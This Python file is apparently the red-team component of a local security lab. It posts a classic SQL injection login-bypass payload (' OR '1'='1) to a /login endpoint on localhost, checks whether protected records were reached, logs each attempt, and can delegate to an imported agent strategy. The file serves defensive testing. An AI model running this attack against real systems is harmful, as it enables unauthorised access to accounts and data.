import json
import os
import uuid
from datetime import datetime, timezone
from pathlib import Path

import requests

try:
    from .pentagi_agent import run_pentagi_sqli_strategy
except ImportError:
    from pentagi_agent import run_pentagi_sqli_strategy

DEFAULT_RED_LOG = Path(__file__).resolve().parent.parent / "logs" / "red.jsonl"
SCHEMA_VERSION = "1.0.0"
BLOCKED_STATUS_CODES = {403, 429}


def iso_now() -> str:
    return datetime.now(timezone.utc).isoformat()


def resolve_red_log_path() -> Path:
    return Path(os.getenv("RED_LOG", str(DEFAULT_RED_LOG)))


def resolve_red_session_id() -> str:
    run_id = str(os.getenv("RUN_ID") or "manual").strip() or "manual"
    return str(os.getenv("RED_SESSION_ID") or f"red-sqli-{run_id}").strip()


def append_jsonl(path: Path, payload: dict):
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(payload, ensure_ascii=False) + "\n")


def log_red_event(event: str, **fields):
    payload = {
        "schema_version": SCHEMA_VERSION,
        "event": event,
        "ts": iso_now(),
        "run_id": os.getenv("RUN_ID"),
    }
    payload.update(fields)
    append_jsonl(resolve_red_log_path(), payload)


def _extract_sqli_evidence(response_text: str) -> dict:
    if not response_text:
        return {
            "sqli_bypass": False,
            "protected_records_accessed": False,
            "protected_records": None,
            "records_count": None,
        }
    try:
        payload = json.loads(response_text)
    except Exception:
        return {
            "sqli_bypass": False,
            "protected_records_accessed": False,
            "protected_records": None,
            "records_count": None,
        }
    if not isinstance(payload, dict):
        return {
            "sqli_bypass": False,
            "protected_records_accessed": False,
            "protected_records": None,
            "records_count": None,
        }
    protected_records = payload.get("protected_records")
    protected_access = bool(payload.get("protected_records_accessed"))
    if not protected_access and isinstance(protected_records, str):
        protected_access = protected_records.lower() == "accessible"
    return {
        "sqli_bypass": bool(payload.get("sqli_bypass")),
        "protected_records_accessed": protected_access,
        "protected_records": protected_records,
        "records_count": payload.get("records_count"),
    }


def attack_sql_injection(
    base_url: str | None = None,
    *,
    username: str | None = None,
    password: str | None = None,
) -> dict:
    base_url = (base_url or os.getenv("BASE_URL", "http://127.0.0.1:5000")).rstrip("/")
    url = f"{base_url}/login"
    request_id = uuid.uuid4().hex
    payload_username = str(username or os.getenv("RED_SQLI_USERNAME") or "admin")
    payload_password = str(password or os.getenv("RED_SQLI_PASSWORD") or "' OR '1'='1")
    payload = {
        "username": payload_username,
        "password": payload_password,
    }
    session_id = resolve_red_session_id()

    log_red_event(
        "RED_ATTACK_ATTEMPT",
        request_id=request_id,
        ip="127.0.0.1",
        username=payload["username"],
        target=url,
        attack="SQLI_LOGIN_BYPASS",
        payload_signature="classic_or_true",
        result="ATTEMPT",
    )

    try:
        response = requests.post(
            url,
            data=payload,
            headers={"X-Request-ID": request_id, "X-Session-Id": session_id},
            timeout=5,
        )
    except requests.RequestException as exc:
        result = {
            "request_id": request_id,
            "status_code": None,
            "response": "",
            "error": str(exc),
            "result": "ERROR",
            "attack_blocked": None,
            "sqli_bypass": False,
            "protected_records_accessed": False,
            "protected_records": None,
            "records_count": None,
        }
        log_red_event("RED_ATTACK_RESULT", **result)
        return result

    evidence = _extract_sqli_evidence(response.text or "")
    status_code = response.status_code
    sqli_bypass = bool(evidence.get("sqli_bypass"))
    protected_access = bool(evidence.get("protected_records_accessed"))

    if status_code in BLOCKED_STATUS_CODES:
        result_label = "BLOCKED"
        attack_blocked = True
    elif status_code is None:
        result_label = "ERROR"
        attack_blocked = None
    elif 200 <= status_code < 300:
        if sqli_bypass or protected_access:
            result_label = "SUCCESS"
            attack_blocked = False
        else:
            result_label = "FAILED"
            attack_blocked = None
    elif status_code in {400, 401, 404}:
        result_label = "FAILED"
        attack_blocked = None
    else:
        result_label = "ERROR"
        attack_blocked = None

    result = {
        "request_id": request_id,
        "status_code": status_code,
        "response": response.text,
        "error": "",
        "result": result_label,
        "attack_blocked": attack_blocked,
        "sqli_bypass": sqli_bypass,
        "protected_records_accessed": protected_access,
        "protected_records": evidence.get("protected_records"),
        "records_count": evidence.get("records_count"),
    }
    log_red_event("RED_ATTACK_RESULT", **result)
    return result


def resolve_red_provider() -> str:
    return (os.getenv("RED_PROVIDER", "pentagi") or "pentagi").strip().lower()


def run_selected_attack(
    base_url: str | None = None,
    provider: str | None = None,
    *,
    username: str | None = None,
    password: str | None = None,
) -> dict:
    selected = (provider or resolve_red_provider()).strip().lower()
    base = (base_url or os.getenv("BASE_URL", "http://127.0.0.1:5000")).rstrip("/")

    if selected in {"legacy", "default", "sqli"}:
        log_red_event("RED_PROVIDER_SELECTED", provider="legacy")
        return attack_sql_injection(base_url=base, username=username, password=password)

    if selected == "pentagi":
        log_red_event("RED_PROVIDER_SELECTED", provider="pentagi")
        return run_pentagi_sqli_strategy(base_url=base, log_red_event=log_red_event)

    log_red_event(
        "RED_PROVIDER_UNSUPPORTED",
        provider_requested=selected,
        fallback_provider="pentagi",
    )
    log_red_event("RED_PROVIDER_SELECTED", provider="pentagi")
    return run_pentagi_sqli_strategy(base_url=base, log_red_event=log_red_event)


if __name__ == "__main__":
    attack_result = run_selected_attack()
    print(json.dumps(attack_result, ensure_ascii=False))

    if attack_result.get("status_code") is None:
        raise SystemExit(1)
